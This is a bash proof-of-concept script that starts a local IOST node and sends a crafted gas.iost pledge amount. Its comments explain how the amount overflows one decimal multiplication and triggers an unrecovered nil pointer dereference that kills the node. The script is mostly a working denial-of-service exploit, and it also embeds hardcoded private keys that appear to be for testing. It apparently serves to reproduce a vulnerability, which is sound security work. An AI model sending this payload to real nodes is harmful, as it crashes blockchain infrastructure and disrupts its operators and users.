#!/usr/bin/env bash
# Reachability probe: decimal overflow in gas.iost pledge()
#   limitDelta = pledge.Mul(GasLimit=300) overflows -> Mul returns nil (sets Err on pledge)
#   gasDelta   = pledge.Mul(GasImmediateReward=100) does NOT overflow -> nil guard passes
#   later: limitNew = limitOld.Rescale(2).Add(limitDelta.Rescale(2))  -> nil pointer deref
#   there is no recover() anywhere in the execution path -> process dies.
set -u
export LD_LIBRARY_PATH="$PWD/vm/v8vm/v8/libv8/_linux_amd64"
ADMIN_KEY="K1AqHEnk8Y4PEeY2UzyQJEUUgFhDK21tUGsoG49Mrqgx8n69iMWR91UdDYeAr6tWotNEtdSeNiiqguJwZNVP4sB"
PROD_KEY="1rANSfcRzr4HkhbUFZ7L1Zp69JZZHiDDq5v7dNSbbEqeU4jxy3fszV4HGiaLQEyqVpS1dKT9g7zCVRxBVzuiUzB"
IW=(./bin/iwallet -s 127.0.0.1:30002 --chain_id 1020 --account_dir /tmp/iw --expiration 90)
rm -rf /tmp/iw; mkdir -p /tmp/iw
sep() { echo; echo "===== $* ====="; }
head_of() { curl -s -m 5 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | /usr/bin/env python3 -c "import sys,json;d=json.load(sys.stdin);print(d.get('head_block'),d.get('head_block_hash'))" 2>/dev/null; }
alive() { kill -0 "$(cat /tmp/node.pid)" 2>/dev/null && echo yes || echo no; }
rss() { awk '/VmRSS/{print $2/1024" MB"}' /proc/"$(cat /tmp/node.pid)"/status 2>/dev/null || echo dead; }

cat > /tmp/n.yml <<YML
acc:
  id: producer000
  seckey: "$PROD_KEY"
  algorithm: ed25519
genesis: config/genesis
vm:
  jspath: vm/v8vm/v8/libjs/
  loglevel: ""
  maxTxLimitTime: 200
db:
  ldbpath: storageG
p2p:
  listenaddr: 127.0.0.1:30000
  seednodes: []
  chainid: 1020
  version: 1
  datapath: p2pG
  inboundConn: 20
  outboundConn: 10
  adminPort: 30005
rpc:
  enable: true
  gatewayaddr: 127.0.0.1:30001
  grpcaddr: 127.0.0.1:30002
  trytx: false
  exectx: false
  allowOrigins:
    - "*"
debug:
  listenaddr: 127.0.0.1:30003
log:
  filelog:
    path: logsG
    level: info
    enable: true
  consolelog:
    level: info
    enable: true
YML
rm -rf storageG p2pG logsG; mkdir -p storageG p2pG logsG
(./bin/iserver -f /tmp/n.yml > nodeG.log 2>&1 & echo $! > /tmp/node.pid)
for _ in $(seq 1 60); do curl -s -m 2 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | grep -q head_block && break; sleep 2; done
sleep 6
"${IW[@]}" account import admin "$ADMIN_KEY" 2>&1 | tail -1
"${IW[@]}" account import producer000 "$PROD_KEY" 2>&1 | tail -1

sep "baseline"
echo "  head=$(head_of)  alive=$(alive)  rss=$(rss)"

sep "sanity: 9223372036.85477581 (both deltas overflow -> expect 'gas overflow', node survives)"
timeout 60 "${IW[@]}" call gas.iost pledge '["admin","producer000","9223372036.85477581"]' --account admin 2>&1 | grep -aE "statusCode|message|SUCCESS|ERROR|gas overflow" | head -6
sleep 3; echo "  alive=$(alive)  head=$(head_of)  rss=$(rss)"

sep "attack: 307445734.56182587 (limitDelta overflows, gasDelta does not)"
timeout 60 "${IW[@]}" call gas.iost pledge '["admin","producer000","307445734.56182587"]' --account admin 2>&1 | tee /tmp/pl.out | grep -aE "statusCode|message|SUCCESS|ERROR|panic|runtime error|nil pointer" | head -10
sleep 6
echo "  alive=$(alive)  head=$(head_of)  rss=$(rss)"

sep "node log tail"
tail -20 nodeG.log
sep "panic / fatal lines"
grep -anE "panic:|nil pointer|fatal error|SIGSEGV|Fatalf" nodeG.log | tail -8
